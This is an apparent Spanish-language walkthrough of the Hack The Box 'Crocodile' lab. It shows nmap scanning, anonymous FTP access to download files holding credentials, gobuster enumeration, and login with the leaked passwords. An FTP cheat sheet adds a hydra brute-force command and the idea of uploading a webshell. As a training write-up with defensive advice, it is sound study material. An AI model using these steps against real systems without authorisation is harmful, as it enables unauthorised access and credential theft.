# Crocodile — HTB Starting Point (Tier 1)

**SO:** Linux · **Dificultad:** Very Easy · **Tema:** FTP + enumeración web

## Resumen
FTP con **login anónimo** que expone archivos con **credenciales**. Luego se enumera la web, se encuentra un panel de login y se usan esas credenciales para entrar.

## Pasos

**1. Escaneo**
```bash
nmap -sV -Pn <IP>
```
Puertos **21** (FTP) y **80** (HTTP) abiertos.

**2. FTP anónimo**
```bash
ftp <IP>
# usuario: anonymous
# contraseña: (vacía o cualquier cosa)
```
Dentro, listar y descargar:
```
ls
get allowed.userlist
get allowed.userlist.passwd
exit
```
Esos archivos contienen **usuarios** y **contraseñas**.

**3. Enumeración web**
```bash
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt
```
Se descubre un panel de login (ej. `/login.php`).

**4. Acceso**
Usar las credenciales sacadas del FTP en el panel de login → dentro aparece la **flag**.

## Lección
- **FTP anónimo** = cualquiera entra y descarga archivos. Mala configuración clásica.
- Credenciales filtradas en un servicio → **reutilizarlas en otro** (aquí, FTP → web).
- Siempre enumerar la web con gobuster para encontrar paneles ocultos.

**OWASP:** A05:2021 – Security Misconfiguration

---

## Extra: enumeración de FTP (kit completo del tema)

**Puerto:** 21 (control), 20 (datos en modo activo).

**Login anónimo (lo primero a probar):**
```bash
ftp <IP>
# user: anonymous / pass: (vacío)
```
o directo:
```bash
wget -r ftp://anonymous:anonymous@<IP>/      # descargar todo recursivo
```

**Comandos dentro de ftp:**
```
ls / dir        # listar
cd carpeta      # moverse
get archivo     # descargar uno
mget *          # descargar varios
binary          # modo binario (para no corromper archivos)
put archivo     # subir (si hay permiso de escritura)
exit
```

**Escaneo con nmap:**
```bash
nmap -p21 --script ftp-anon,ftp-syst,ftp-brute <IP>
```
(`ftp-anon` comprueba login anónimo automáticamente.)

**Qué buscar:** login anónimo, archivos con credenciales/config, permiso de **escritura** (para subir una webshell si el FTP sirve la carpeta web).

**Fuerza bruta (si hay usuario pero no contraseña):**
```bash
hydra -l usuario -P rockyou.txt ftp://<IP>
```

**Defensa:** desactivar el acceso anónimo, no servir archivos sensibles por FTP, usar FTPS/SFTP.
